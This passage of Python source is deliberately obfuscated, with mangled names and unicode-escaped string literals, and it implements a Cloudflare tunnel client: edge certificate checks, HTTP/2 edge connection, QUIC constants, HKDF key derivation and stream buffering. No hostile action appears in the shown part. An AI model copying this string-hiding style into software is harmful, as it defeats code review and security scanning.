    O0_var_1063 = _attr(O0_var_1060.issuer, x509.oid.NameOID.ORGANIZATION_NAME)
    O0_var_1064 = _attr(O0_var_1060.issuer, x509.oid.NameOID.ORGANIZATIONAL_UNIT_NAME)
    O0_var_1065 = _attr(O0_var_1060.subject, x509.oid.NameOID.COMMON_NAME)
    if O0_var_1063 != codecs.decode('\\u0043\\u006c\\u006f\\u0075\\u0064\\u0046\\u006c\\u0061\\u0072\\u0065\\u002c\\u0020\\u0049\\u006e\\u0063\\u002e', 'unicode_escape'):
        raise OSError(codecs.decode('\\u0065\\u0064\\u0067\\u0065\\u0020\\u0063\\u0065\\u0072\\u0074\\u0069\\u0066\\u0069\\u0063\\u0061\\u0074\\u0065\\u0020\\u0076\\u0065\\u0072\\u0069\\u0066\\u0069\\u0063\\u0061\\u0074\\u0069\\u006f\\u006e\\u0020\\u0066\\u0061\\u0069\\u006c\\u0065\\u0064\\u003a\\u0020\\u0069\\u0073\\u0073\\u0075\\u0065\\u0072\\u0020\\u004f\\u0020\\u006d\\u0069\\u0073\\u006d\\u0061\\u0074\\u0063\\u0068\\u003a\\u0020\\u0025\\u0072', 'unicode_escape') % O0_var_1063)
    if not str(O0_var_1064 or codecs.decode('', 'unicode_escape')).startswith(codecs.decode('\\u0043\\u006c\\u006f\\u0075\\u0064\\u0046\\u006c\\u0061\\u0072\\u0065\\u0020\\u004f\\u0072\\u0069\\u0067\\u0069\\u006e\\u0020\\u0053\\u0053\\u004c', 'unicode_escape')):
        raise OSError(codecs.decode('\\u0065\\u0064\\u0067\\u0065\\u0020\\u0063\\u0065\\u0072\\u0074\\u0069\\u0066\\u0069\\u0063\\u0061\\u0074\\u0065\\u0020\\u0076\\u0065\\u0072\\u0069\\u0066\\u0069\\u0063\\u0061\\u0074\\u0069\\u006f\\u006e\\u0020\\u0066\\u0061\\u0069\\u006c\\u0065\\u0064\\u003a\\u0020\\u0069\\u0073\\u0073\\u0075\\u0065\\u0072\\u0020\\u004f\\u0055\\u0020\\u006d\\u0069\\u0073\\u006d\\u0061\\u0074\\u0063\\u0068\\u003a\\u0020\\u0025\\u0072', 'unicode_escape') % O0_var_1064)
    if O0_var_1065 != codecs.decode('\\u0043\\u006c\\u006f\\u0075\\u0064\\u0046\\u006c\\u0061\\u0072\\u0065\\u0020\\u004f\\u0072\\u0069\\u0067\\u0069\\u006e\\u0020\\u0043\\u0065\\u0072\\u0074\\u0069\\u0066\\u0069\\u0063\\u0061\\u0074\\u0065', 'unicode_escape'):
        raise OSError(codecs.decode('\\u0065\\u0064\\u0067\\u0065\\u0020\\u0063\\u0065\\u0072\\u0074\\u0069\\u0066\\u0069\\u0063\\u0061\\u0074\\u0065\\u0020\\u0076\\u0065\\u0072\\u0069\\u0066\\u0069\\u0063\\u0061\\u0074\\u0069\\u006f\\u006e\\u0020\\u0066\\u0061\\u0069\\u006c\\u0065\\u0064\\u003a\\u0020\\u0073\\u0075\\u0062\\u006a\\u0065\\u0063\\u0074\\u0020\\u0043\\u004e\\u0020\\u006d\\u0069\\u0073\\u006d\\u0061\\u0074\\u0063\\u0068\\u003a\\u0020\\u0025\\u0072', 'unicode_escape') % O0_var_1065)
    try:
        O0_var_1066 = O0_var_1060.extensions.get_extension_for_class(x509.SubjectAlternativeName).value
        O0_var_1067 = O0_var_1066.get_values_for_type(x509.DNSName)
    except x509.ExtensionNotFound:
        O0_var_1067 = []
    if not _edge_san_covers_h2(O0_var_1067):
        raise OSError(codecs.decode('\\u0065\\u0064\\u0067\\u0065\\u0020\\u0063\\u0065\\u0072\\u0074\\u0069\\u0066\\u0069\\u0063\\u0061\\u0074\\u0065\\u0020\\u0076\\u0065\\u0072\\u0069\\u0066\\u0069\\u0063\\u0061\\u0074\\u0069\\u006f\\u006e\\u0020\\u0066\\u0061\\u0069\\u006c\\u0065\\u0064\\u003a\\u0020\\u0053\\u0041\\u004e\\u0020\\u0064\\u006f\\u0065\\u0073\\u0020\\u006e\\u006f\\u0074\\u0020\\u0063\\u006f\\u0076\\u0065\\u0072\\u0020\\u0068\\u0032\\u002e\\u0063\\u0066\\u0074\\u0075\\u006e\\u006e\\u0065\\u006c\\u002e\\u0063\\u006f\\u006d', 'unicode_escape'))

def O0_fn_30(verify_certificate, logger):
    O0_var_1068 = list(EDGE_HOSTS)
    secrets.SystemRandom().shuffle(O0_var_1068)
    O0_var_1069 = None
    for O0_var_1070 in O0_var_1068:
        O0_var_1071 = None
        O0_var_1072 = None
        try:
            O0_var_1071 = socket.create_connection((O0_var_1070, EDGE_PORT), timeout=10)
            O0_var_1073 = ssl._create_unverified_context()
            O0_var_1073.set_alpn_protocols([codecs.decode('\\u0068\\u0032', 'unicode_escape')])
            O0_var_1072 = O0_var_1073.wrap_socket(O0_var_1071, server_hostname=codecs.decode('\\u0068\\u0032\\u002e\\u0063\\u0066\\u0074\\u0075\\u006e\\u006e\\u0065\\u006c\\u002e\\u0063\\u006f\\u006d', 'unicode_escape'))
            if verify_certificate:
                O0_fn_29(O0_var_1072)
            if O0_var_1072.selected_alpn_protocol() not in {None, codecs.decode('\\u0068\\u0032', 'unicode_escape')}:
                raise OSError(codecs.decode('\\u0065\\u0064\\u0067\\u0065\\u0020\\u0064\\u0069\\u0064\\u0020\\u006e\\u006f\\u0074\\u0020\\u006e\\u0065\\u0067\\u006f\\u0074\\u0069\\u0061\\u0074\\u0065\\u0020\\u0068\\u0032', 'unicode_escape'))
            O0_var_1072.settimeout(ARGO_IDLE_TIMEOUT if ARGO_IDLE_TIMEOUT > 0 else None)
            logger.info(codecs.decode('\\u0063\\u006f\\u006e\\u006e\\u0065\\u0063\\u0074\\u0065\\u0064\\u0020\\u0074\\u006f\\u0020\\u0025\\u0073\\u003a\\u0025\\u0064', 'unicode_escape'), O0_var_1070, EDGE_PORT)
            return O0_var_1072
        except (OSError, ssl.SSLError) as exc:
            O0_var_1069 = exc
            if O0_var_1072 is not None:
                O0_var_1072.close()
            elif O0_var_1071 is not None:
                O0_var_1071.close()
            logger.warning(codecs.decode('\\u0065\\u0064\\u0067\\u0065\\u0020\\u0025\\u0073\\u0020\\u0066\\u0061\\u0069\\u006c\\u0065\\u0064\\u003a\\u0020\\u0025\\u0073', 'unicode_escape'), O0_var_1070, exc)
    raise OSError(codecs.decode('\\u0061\\u006c\\u006c\\u0020\\u0043\\u006c\\u006f\\u0075\\u0064\\u0066\\u006c\\u0061\\u0072\\u0065\\u0020\\u0065\\u0064\\u0067\\u0065\\u0073\\u0020\\u0066\\u0061\\u0069\\u006c\\u0065\\u0064\\u003a\\u0020\\u0025\\u0073', 'unicode_escape') % O0_var_1069)
QUIC_DATA_STREAM_SIGNATURE = bytes.fromhex(codecs.decode('\\u0030\\u0061\\u0033\\u0036\\u0063\\u0064\\u0031\\u0032\\u0061\\u0031\\u0033\\u0065', 'unicode_escape'))
QUIC_RPC_STREAM_SIGNATURE = bytes.fromhex(codecs.decode('\\u0035\\u0032\\u0062\\u0062\\u0038\\u0032\\u0035\\u0063\\u0064\\u0062\\u0036\\u0035', 'unicode_escape'))
QUIC_DATA_STREAM_PREAMBLE = QUIC_DATA_STREAM_SIGNATURE + b'01'
QUIC_RPC_STREAM_PREAMBLE = QUIC_RPC_STREAM_SIGNATURE + b'01'
QUIC_CONNECTION_TYPE = {codecs.decode('\\u0068\\u0074\\u0074\\u0070', 'unicode_escape'): 0, codecs.decode('\\u0077\\u0065\\u0062\\u0073\\u006f\\u0063\\u006b\\u0065\\u0074', 'unicode_escape'): 1, codecs.decode('\\u0074\\u0063\\u0070', 'unicode_escape'): 2}
QUIC_META_METHOD = codecs.decode('\\u0048\\u0074\\u0074\\u0070\\u004d\\u0065\\u0074\\u0068\\u006f\\u0064', 'unicode_escape')
QUIC_META_HOST = codecs.decode('\\u0048\\u0074\\u0074\\u0070\\u0048\\u006f\\u0073\\u0074', 'unicode_escape')
QUIC_META_STATUS = codecs.decode('\\u0048\\u0074\\u0074\\u0070\\u0053\\u0074\\u0061\\u0074\\u0075\\u0073', 'unicode_escape')
QUIC_META_HEADER = codecs.decode('\\u0048\\u0074\\u0074\\u0070\\u0048\\u0065\\u0061\\u0064\\u0065\\u0072', 'unicode_escape')
QUIC_VERSION = 1
QUIC_ALPN = codecs.decode('\\u0061\\u0072\\u0067\\u006f\\u0074\\u0075\\u006e\\u006e\\u0065\\u006c', 'unicode_escape')
QUIC_SERVER_NAME = codecs.decode('\\u0071\\u0075\\u0069\\u0063\\u002e\\u0063\\u0066\\u0074\\u0075\\u006e\\u006e\\u0065\\u006c\\u002e\\u0063\\u006f\\u006d', 'unicode_escape')
QUIC_INITIAL_SALT = bytes.fromhex(codecs.decode('\\u0033\\u0038\\u0037\\u0036\\u0032\\u0063\\u0066\\u0037\\u0066\\u0035\\u0035\\u0039\\u0033\\u0034\\u0062\\u0033\\u0034\\u0064\\u0031\\u0037\\u0039\\u0061\\u0065\\u0036\\u0061\\u0034\\u0063\\u0038\\u0030\\u0063\\u0061\\u0064\\u0063\\u0063\\u0062\\u0062\\u0037\\u0066\\u0030\\u0061', 'unicode_escape'))
QUIC_HRR_RANDOM = bytes.fromhex(codecs.decode('\\u0063\\u0066\\u0032\\u0031\\u0061\\u0064\\u0037\\u0034\\u0065\\u0035\\u0039\\u0061\\u0036\\u0031\\u0031\\u0031\\u0062\\u0065\\u0031\\u0064\\u0038\\u0063\\u0030\\u0032\\u0031\\u0065\\u0036\\u0035\\u0062\\u0038\\u0039\\u0031\\u0063\\u0032\\u0061\\u0032\\u0031\\u0031\\u0031\\u0036\\u0037\\u0061\\u0062\\u0062\\u0038\\u0063\\u0035\\u0065\\u0030\\u0037\\u0039\\u0065\\u0030\\u0039\\u0065\\u0032\\u0063\\u0038\\u0061\\u0038\\u0033\\u0033\\u0039\\u0063', 'unicode_escape'))
QUIC_SAMPLE_SIZE = 16
QUIC_PN_LEN = 4
QUIC_MAX_PACKET = 1232
QUIC_MIN_INITIAL = 1200
QUIC_EPOCH_INITIAL, QUIC_EPOCH_HANDSHAKE, QUIC_EPOCH_APPLICATION = (0, 1, 2)
QUIC_EPOCH_NAMES = (codecs.decode('\\u0069\\u006e\\u0069\\u0074\\u0069\\u0061\\u006c', 'unicode_escape'), codecs.decode('\\u0068\\u0061\\u006e\\u0064\\u0073\\u0068\\u0061\\u006b\\u0065', 'unicode_escape'), codecs.decode('\\u006f\\u006e\\u0065\\u002d\\u0072\\u0074\\u0074', 'unicode_escape'))
QUIC_FRAME = {codecs.decode('\\u0070\\u0061\\u0064\\u0064\\u0069\\u006e\\u0067', 'unicode_escape'): 0, codecs.decode('\\u0070\\u0069\\u006e\\u0067', 'unicode_escape'): 1, codecs.decode('\\u0061\\u0063\\u006b', 'unicode_escape'): 2, codecs.decode('\\u0061\\u0063\\u006b\\u005f\\u0065\\u0063\\u006e', 'unicode_escape'): 3, codecs.decode('\\u0072\\u0065\\u0073\\u0065\\u0074\\u005f\\u0073\\u0074\\u0072\\u0065\\u0061\\u006d', 'unicode_escape'): 4, codecs.decode('\\u0073\\u0074\\u006f\\u0070\\u005f\\u0073\\u0065\\u006e\\u0064\\u0069\\u006e\\u0067', 'unicode_escape'): 5, codecs.decode('\\u0063\\u0072\\u0079\\u0070\\u0074\\u006f', 'unicode_escape'): 6, codecs.decode('\\u006e\\u0065\\u0077\\u005f\\u0074\\u006f\\u006b\\u0065\\u006e', 'unicode_escape'): 7, codecs.decode('\\u0073\\u0074\\u0072\\u0065\\u0061\\u006d', 'unicode_escape'): 8, codecs.decode('\\u006d\\u0061\\u0078\\u005f\\u0064\\u0061\\u0074\\u0061', 'unicode_escape'): 16, codecs.decode('\\u006d\\u0061\\u0078\\u005f\\u0073\\u0074\\u0072\\u0065\\u0061\\u006d\\u005f\\u0064\\u0061\\u0074\\u0061', 'unicode_escape'): 17, codecs.decode('\\u006d\\u0061\\u0078\\u005f\\u0073\\u0074\\u0072\\u0065\\u0061\\u006d\\u0073\\u005f\\u0062\\u0069\\u0064\\u0069', 'unicode_escape'): 18, codecs.decode('\\u006d\\u0061\\u0078\\u005f\\u0073\\u0074\\u0072\\u0065\\u0061\\u006d\\u0073\\u005f\\u0075\\u006e\\u0069', 'unicode_escape'): 19, codecs.decode('\\u006e\\u0065\\u0077\\u005f\\u0063\\u006f\\u006e\\u006e\\u0065\\u0063\\u0074\\u0069\\u006f\\u006e\\u005f\\u0069\\u0064', 'unicode_escape'): 24, codecs.decode('\\u0072\\u0065\\u0074\\u0069\\u0072\\u0065\\u005f\\u0063\\u006f\\u006e\\u006e\\u0065\\u0063\\u0074\\u0069\\u006f\\u006e\\u005f\\u0069\\u0064', 'unicode_escape'): 25, codecs.decode('\\u0070\\u0061\\u0074\\u0068\\u005f\\u0063\\u0068\\u0061\\u006c\\u006c\\u0065\\u006e\\u0067\\u0065', 'unicode_escape'): 26, codecs.decode('\\u0070\\u0061\\u0074\\u0068\\u005f\\u0072\\u0065\\u0073\\u0070\\u006f\\u006e\\u0073\\u0065', 'unicode_escape'): 27, codecs.decode('\\u0074\\u0072\\u0061\\u006e\\u0073\\u0070\\u006f\\u0072\\u0074\\u005f\\u0063\\u006c\\u006f\\u0073\\u0065', 'unicode_escape'): 28, codecs.decode('\\u0061\\u0070\\u0070\\u006c\\u0069\\u0063\\u0061\\u0074\\u0069\\u006f\\u006e\\u005f\\u0063\\u006c\\u006f\\u0073\\u0065', 'unicode_escape'): 29, codecs.decode('\\u0068\\u0061\\u006e\\u0064\\u0073\\u0068\\u0061\\u006b\\u0065\\u005f\\u0064\\u006f\\u006e\\u0065', 'unicode_escape'): 30, codecs.decode('\\u0064\\u0061\\u0074\\u0061\\u0067\\u0072\\u0061\\u006d', 'unicode_escape'): 48, codecs.decode('\\u0064\\u0061\\u0074\\u0061\\u0067\\u0072\\u0061\\u006d\\u005f\\u006c\\u0065\\u006e', 'unicode_escape'): 49}
QUIC_PARAM = {codecs.decode('\\u006f\\u0072\\u0069\\u0067\\u0069\\u006e\\u0061\\u006c\\u005f\\u0064\\u0065\\u0073\\u0074\\u0069\\u006e\\u0061\\u0074\\u0069\\u006f\\u006e\\u005f\\u0063\\u006f\\u006e\\u006e\\u0065\\u0063\\u0074\\u0069\\u006f\\u006e\\u005f\\u0069\\u0064', 'unicode_escape'): 0, codecs.decode('\\u006d\\u0061\\u0078\\u005f\\u0069\\u0064\\u006c\\u0065\\u005f\\u0074\\u0069\\u006d\\u0065\\u006f\\u0075\\u0074', 'unicode_escape'): 1, codecs.decode('\\u0073\\u0074\\u0061\\u0074\\u0065\\u006c\\u0065\\u0073\\u0073\\u005f\\u0072\\u0065\\u0073\\u0065\\u0074\\u005f\\u0074\\u006f\\u006b\\u0065\\u006e', 'unicode_escape'): 2, codecs.decode('\\u006d\\u0061\\u0078\\u005f\\u0075\\u0064\\u0070\\u005f\\u0070\\u0061\\u0079\\u006c\\u006f\\u0061\\u0064\\u005f\\u0073\\u0069\\u007a\\u0065', 'unicode_escape'): 3, codecs.decode('\\u0069\\u006e\\u0069\\u0074\\u0069\\u0061\\u006c\\u005f\\u006d\\u0061\\u0078\\u005f\\u0064\\u0061\\u0074\\u0061', 'unicode_escape'): 4, codecs.decode('\\u0069\\u006e\\u0069\\u0074\\u0069\\u0061\\u006c\\u005f\\u006d\\u0061\\u0078\\u005f\\u0073\\u0074\\u0072\\u0065\\u0061\\u006d\\u005f\\u0064\\u0061\\u0074\\u0061\\u005f\\u0062\\u0069\\u0064\\u0069\\u005f\\u006c\\u006f\\u0063\\u0061\\u006c', 'unicode_escape'): 5, codecs.decode('\\u0069\\u006e\\u0069\\u0074\\u0069\\u0061\\u006c\\u005f\\u006d\\u0061\\u0078\\u005f\\u0073\\u0074\\u0072\\u0065\\u0061\\u006d\\u005f\\u0064\\u0061\\u0074\\u0061\\u005f\\u0062\\u0069\\u0064\\u0069\\u005f\\u0072\\u0065\\u006d\\u006f\\u0074\\u0065', 'unicode_escape'): 6, codecs.decode('\\u0069\\u006e\\u0069\\u0074\\u0069\\u0061\\u006c\\u005f\\u006d\\u0061\\u0078\\u005f\\u0073\\u0074\\u0072\\u0065\\u0061\\u006d\\u005f\\u0064\\u0061\\u0074\\u0061\\u005f\\u0075\\u006e\\u0069', 'unicode_escape'): 7, codecs.decode('\\u0069\\u006e\\u0069\\u0074\\u0069\\u0061\\u006c\\u005f\\u006d\\u0061\\u0078\\u005f\\u0073\\u0074\\u0072\\u0065\\u0061\\u006d\\u0073\\u005f\\u0062\\u0069\\u0064\\u0069', 'unicode_escape'): 8, codecs.decode('\\u0069\\u006e\\u0069\\u0074\\u0069\\u0061\\u006c\\u005f\\u006d\\u0061\\u0078\\u005f\\u0073\\u0074\\u0072\\u0065\\u0061\\u006d\\u0073\\u005f\\u0075\\u006e\\u0069', 'unicode_escape'): 9, codecs.decode('\\u0061\\u0063\\u006b\\u005f\\u0064\\u0065\\u006c\\u0061\\u0079\\u005f\\u0065\\u0078\\u0070\\u006f\\u006e\\u0065\\u006e\\u0074', 'unicode_escape'): 10, codecs.decode('\\u006d\\u0061\\u0078\\u005f\\u0061\\u0063\\u006b\\u005f\\u0064\\u0065\\u006c\\u0061\\u0079', 'unicode_escape'): 11, codecs.decode('\\u0064\\u0069\\u0073\\u0061\\u0062\\u006c\\u0065\\u005f\\u0061\\u0063\\u0074\\u0069\\u0076\\u0065\\u005f\\u006d\\u0069\\u0067\\u0072\\u0061\\u0074\\u0069\\u006f\\u006e', 'unicode_escape'): 12, codecs.decode('\\u0061\\u0063\\u0074\\u0069\\u0076\\u0065\\u005f\\u0063\\u006f\\u006e\\u006e\\u0065\\u0063\\u0074\\u0069\\u006f\\u006e\\u005f\\u0069\\u0064\\u005f\\u006c\\u0069\\u006d\\u0069\\u0074', 'unicode_escape'): 14, codecs.decode('\\u0069\\u006e\\u0069\\u0074\\u0069\\u0061\\u006c\\u005f\\u0073\\u006f\\u0075\\u0072\\u0063\\u0065\\u005f\\u0063\\u006f\\u006e\\u006e\\u0065\\u0063\\u0074\\u0069\\u006f\\u006e\\u005f\\u0069\\u0064', 'unicode_escape'): 15, codecs.decode('\\u0072\\u0065\\u0074\\u0072\\u0079\\u005f\\u0073\\u006f\\u0075\\u0072\\u0063\\u0065\\u005f\\u0063\\u006f\\u006e\\u006e\\u0065\\u0063\\u0074\\u0069\\u006f\\u006e\\u005f\\u0069\\u0064', 'unicode_escape'): 16, codecs.decode('\\u006d\\u0061\\u0078\\u005f\\u0064\\u0061\\u0074\\u0061\\u0067\\u0072\\u0061\\u006d\\u005f\\u0066\\u0072\\u0061\\u006d\\u0065\\u005f\\u0073\\u0069\\u007a\\u0065', 'unicode_escape'): 32}

def O0_fn_31(O0_var_1074):
    O0_var_1075 = int(O0_var_1074)
    if O0_var_1075 < 64:
        return 1
    if O0_var_1075 < 16384:
        return 2
    if O0_var_1075 < 1073741824:
        return 4
    return 8

def O0_fn_32(O0_var_1076):
    O0_var_1077 = int(O0_var_1076)
    if O0_var_1077 < 64:
        return bytes([O0_var_1077])
    if O0_var_1077 < 16384:
        return bytes([64 | O0_var_1077 >> 8, O0_var_1077 & 255])
    if O0_var_1077 < 1073741824:
        return bytes([128 | O0_var_1077 >> 24 & 63, O0_var_1077 >> 16 & 255, O0_var_1077 >> 8 & 255, O0_var_1077 & 255])
    return bytes([192 | O0_var_1077 >> 56 & 63]) + O0_var_1077.to_bytes(8, codecs.decode('\\u0062\\u0069\\u0067', 'unicode_escape'))[1:]

def O0_fn_33(O0_var_1078, O0_var_1079):
    if len(O0_var_1078) - O0_var_1079 < 1:
        return None
    O0_var_1080 = O0_var_1078[O0_var_1079]
    O0_var_1081 = 1 << (O0_var_1080 >> 6)
    if len(O0_var_1078) - O0_var_1079 < O0_var_1081:
        return None
    O0_var_1082 = O0_var_1080 & 63
    for O0_var_1083 in range(1, O0_var_1081):
        O0_var_1082 = O0_var_1082 << 8 | O0_var_1078[O0_var_1079 + O0_var_1083]
    return (O0_var_1082, O0_var_1081)

def _ranges_remove(O0_var_1084, O0_var_1085, O0_var_1086):
    O0_var_1087 = []
    for O0_var_1088 in O0_var_1084:
        O0_var_1089, O0_var_1090 = (O0_var_1088[codecs.decode('\\u0073\\u0074\\u0061\\u0072\\u0074', 'unicode_escape')], O0_var_1088[codecs.decode('\\u0073\\u0074\\u0061\\u0072\\u0074', 'unicode_escape')] + O0_var_1088[codecs.decode('\\u006c\\u0065\\u006e\\u0067\\u0074\\u0068', 'unicode_escape')])
        if O0_var_1090 <= O0_var_1085 or O0_var_1089 >= O0_var_1086:
            O0_var_1087.append(O0_var_1088)
            continue
        if O0_var_1089 < O0_var_1085:
            O0_var_1087.append({codecs.decode('\\u0073\\u0074\\u0061\\u0072\\u0074', 'unicode_escape'): O0_var_1089, codecs.decode('\\u006c\\u0065\\u006e\\u0067\\u0074\\u0068', 'unicode_escape'): O0_var_1085 - O0_var_1089})
        if O0_var_1090 > O0_var_1086:
            O0_var_1087.append({codecs.decode('\\u0073\\u0074\\u0061\\u0072\\u0074', 'unicode_escape'): O0_var_1086, codecs.decode('\\u006c\\u0065\\u006e\\u0067\\u0074\\u0068', 'unicode_escape'): O0_var_1090 - O0_var_1086})
    return O0_var_1087

def _ranges_union(O0_var_1091, O0_var_1092):
    O0_var_1093 = sorted(O0_var_1091 + O0_var_1092, key=lambda item: item[codecs.decode('\\u0073\\u0074\\u0061\\u0072\\u0074', 'unicode_escape')])
    O0_var_1094 = []
    for O0_var_1095 in O0_var_1093:
        O0_var_1096 = O0_var_1095[codecs.decode('\\u0073\\u0074\\u0061\\u0072\\u0074', 'unicode_escape')] + O0_var_1095[codecs.decode('\\u006c\\u0065\\u006e\\u0067\\u0074\\u0068', 'unicode_escape')]
        if O0_var_1094 and O0_var_1095[codecs.decode('\\u0073\\u0074\\u0061\\u0072\\u0074', 'unicode_escape')] <= O0_var_1094[-1][codecs.decode('\\u0073\\u0074\\u0061\\u0072\\u0074', 'unicode_escape')] + O0_var_1094[-1][codecs.decode('\\u006c\\u0065\\u006e\\u0067\\u0074\\u0068', 'unicode_escape')]:
            O0_var_1097 = O0_var_1094[-1]
            O0_var_1097[codecs.decode('\\u006c\\u0065\\u006e\\u0067\\u0074\\u0068', 'unicode_escape')] = max(O0_var_1097[codecs.decode('\\u006c\\u0065\\u006e\\u0067\\u0074\\u0068', 'unicode_escape')], O0_var_1096 - O0_var_1097[codecs.decode('\\u0073\\u0074\\u0061\\u0072\\u0074', 'unicode_escape')])
        else:
            O0_var_1094.append({codecs.decode('\\u0073\\u0074\\u0061\\u0072\\u0074', 'unicode_escape'): O0_var_1095[codecs.decode('\\u0073\\u0074\\u0061\\u0072\\u0074', 'unicode_escape')], codecs.decode('\\u006c\\u0065\\u006e\\u0067\\u0074\\u0068', 'unicode_escape'): O0_var_1095[codecs.decode('\\u006c\\u0065\\u006e\\u0067\\u0074\\u0068', 'unicode_escape')]})
    return O0_var_1094

def _hkdf_extract(O0_var_1098, O0_var_1099, O0_var_1100):
    return hmac.new(O0_var_1099, O0_var_1100, O0_var_1098).digest()

def _hkdf_expand(O0_var_1101, O0_var_1102, O0_var_1103, O0_var_1104):
    O0_var_1105 = b''
    O0_var_1106 = b''
    O0_var_1107 = 1
    while len(O0_var_1105) < O0_var_1104:
        O0_var_1106 = hmac.new(O0_var_1102, O0_var_1106 + O0_var_1103 + bytes([O0_var_1107]), O0_var_1101).digest()
        O0_var_1105 += O0_var_1106
        O0_var_1107 += 1
    return O0_var_1105[:O0_var_1104]

def O0_fn_34(O0_var_1108, O0_var_1109, O0_var_1110, O0_var_1111, O0_var_1112):
    O0_var_1113 = b'tls13 ' + (O0_var_1110.encode() if isinstance(O0_var_1110, str) else O0_var_1110)
    O0_var_1114 = O0_var_1111 or b''
    O0_var_1115 = bytes([O0_var_1112 >> 8 & 255, O0_var_1112 & 255]) + bytes([len(O0_var_1113)]) + O0_var_1113 + bytes([len(O0_var_1114)]) + O0_var_1114
    return _hkdf_expand(O0_var_1108, O0_var_1109, O0_var_1115, O0_var_1112)

class QuicKeys:

    def __init__(self, O0_var_1116, O0_var_1117, O0_var_1118):
        self.hash = O0_var_1116
        self.cipher_name = O0_var_1117
        self.secret = O0_var_1118
        O0_var_1119 = 32 if O0_var_1117 == codecs.decode('\\u0061\\u0065\\u0073\\u002d\\u0032\\u0035\\u0036\\u002d\\u0067\\u0063\\u006d', 'unicode_escape') else 16
        self.key = O0_fn_34(O0_var_1116, O0_var_1118, codecs.decode('\\u0071\\u0075\\u0069\\u0063\\u0020\\u006b\\u0065\\u0079', 'unicode_escape'), b'', O0_var_1119)
        self.iv = O0_fn_34(O0_var_1116, O0_var_1118, codecs.decode('\\u0071\\u0075\\u0069\\u0063\\u0020\\u0069\\u0076', 'unicode_escape'), b'', 12)
        self.hp_key = O0_fn_34(O0_var_1116, O0_var_1118, codecs.decode('\\u0071\\u0075\\u0069\\u0063\\u0020\\u0068\\u0070', 'unicode_escape'), b'', O0_var_1119)
        self.tag_size = 16

    def _nonce(self, O0_var_1120):
        O0_var_1121 = bytearray(self.iv)
        O0_var_1122 = int(O0_var_1120)
        for O0_var_1123 in range(8):
            O0_var_1121[11 - O0_var_1123] ^= O0_var_1122 & 255
            O0_var_1122 >>= 8
        return bytes(O0_var_1121)

    def mask(self, O0_var_1124):
        from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
        O0_var_1125 = Cipher(algorithms.AES(self.hp_key), modes.ECB()).encryptor()
        return (O0_var_1125.update(O0_var_1124) + O0_var_1125.finalize())[:5]

    def seal(self, O0_var_1126, O0_var_1127, O0_var_1128):
        from cryptography.hazmat.primitives.ciphers.aead import AESGCM
        return AESGCM(self.key).encrypt(self._nonce(O0_var_1126), O0_var_1128, O0_var_1127)

    def open(self, O0_var_1129, O0_var_1130, O0_var_1131):
        from cryptography.hazmat.primitives.ciphers.aead import AESGCM
        return AESGCM(self.key).decrypt(self._nonce(O0_var_1129), O0_var_1131, O0_var_1130)

def O0_fn_35(O0_var_1132, O0_var_1133=False):
    O0_var_1134 = QuicKeys(O0_var_1132.hash, O0_var_1132.cipher_name, O0_fn_34(O0_var_1132.hash, O0_var_1132.secret, codecs.decode('\\u0071\\u0075\\u0069\\u0063\\u0020\\u006b\\u0075', 'unicode_escape'), b'', len(O0_var_1132.secret)))
    if O0_var_1133:
        O0_var_1134.hp_key = O0_var_1132.hp_key
    return O0_var_1134

def O0_fn_36(O0_var_1135, O0_var_1136):
    O0_var_1137 = _hkdf_extract(codecs.decode('\\u0073\\u0068\\u0061\\u0032\\u0035\\u0036', 'unicode_escape'), QUIC_INITIAL_SALT, O0_var_1135)
    O0_var_1138 = b'client in' if O0_var_1136 else b'server in'
    O0_var_1139 = b'server in' if O0_var_1136 else b'client in'
    return {codecs.decode('\\u0073\\u0065\\u006e\\u0064', 'unicode_escape'): QuicKeys(codecs.decode('\\u0073\\u0068\\u0061\\u0032\\u0035\\u0036', 'unicode_escape'), codecs.decode('\\u0061\\u0065\\u0073\\u002d\\u0031\\u0032\\u0038\\u002d\\u0067\\u0063\\u006d', 'unicode_escape'), O0_fn_34(codecs.decode('\\u0073\\u0068\\u0061\\u0032\\u0035\\u0036', 'unicode_escape'), O0_var_1137, O0_var_1138, b'', 32)), codecs.decode('\\u0072\\u0065\\u0063\\u0076', 'unicode_escape'): QuicKeys(codecs.decode('\\u0073\\u0068\\u0061\\u0032\\u0035\\u0036', 'unicode_escape'), codecs.decode('\\u0061\\u0065\\u0073\\u002d\\u0031\\u0032\\u0038\\u002d\\u0067\\u0063\\u006d', 'unicode_escape'), O0_fn_34(codecs.decode('\\u0073\\u0068\\u0061\\u0032\\u0035\\u0036', 'unicode_escape'), O0_var_1137, O0_var_1139, b'', 32))}

class QuicByteSender:

    def __init__(self, O0_var_1140):
        self.connection = O0_var_1140
        self.data = b''
        self.pending = []
        self.unacked = []
        self.frontier = 0
        self.fin = False
        self.fin_unacked = False

    @property
    def sent_end(self):
        return len(self.data)

    def append(self, O0_var_1141, O0_var_1142):
        if O0_var_1141:
            self.data += O0_var_1141
            self.pending.append({codecs.decode('\\u0073\\u0074\\u0061\\u0072\\u0074', 'unicode_escape'): len(self.data) - len(O0_var_1141), codecs.decode('\\u006c\\u0065\\u006e\\u0067\\u0074\\u0068', 'unicode_escape'): len(O0_var_1141)})
        if O0_var_1142:
            self.fin = True
            self.fin_unacked = True

    def take(self, O0_var_1143):
        if not self.pending or O0_var_1143 <= 0:
            return None
        O0_var_1144 = self.pending[0]
        O0_var_1145 = min(O0_var_1144[codecs.decode('\\u006c\\u0065\\u006e\\u0067\\u0074\\u0068', 'unicode_escape')], O0_var_1143)
        O0_var_1146 = {codecs.decode('\\u0073\\u0074\\u0061\\u0072\\u0074', 'unicode_escape'): O0_var_1144[codecs.decode('\\u0073\\u0074\\u0061\\u0072\\u0074', 'unicode_escape')], codecs.decode('\\u006c\\u0065\\u006e\\u0067\\u0074\\u0068', 'unicode_escape'): O0_var_1145}
        O0_var_1144[codecs.decode('\\u0073\\u0074\\u0061\\u0072\\u0074', 'unicode_escape')] += O0_var_1145
        O0_var_1144[codecs.decode('\\u006c\\u0065\\u006e\\u0067\\u0074\\u0068', 'unicode_escape')] -= O0_var_1145
        if not O0_var_1144[codecs.decode('\\u006c\\u0065\\u006e\\u0067\\u0074\\u0068', 'unicode_escape')]:
            self.pending.pop(0)
        O0_var_1146[codecs.decode('\\u0062\\u0079\\u0074\\u0065\\u0073', 'unicode_escape')] = self.data[O0_var_1146[codecs.decode('\\u0073\\u0074\\u0061\\u0072\\u0074', 'unicode_escape')]:O0_var_1146[codecs.decode('\\u0073\\u0074\\u0061\\u0072\\u0074', 'unicode_escape')] + O0_var_1145]
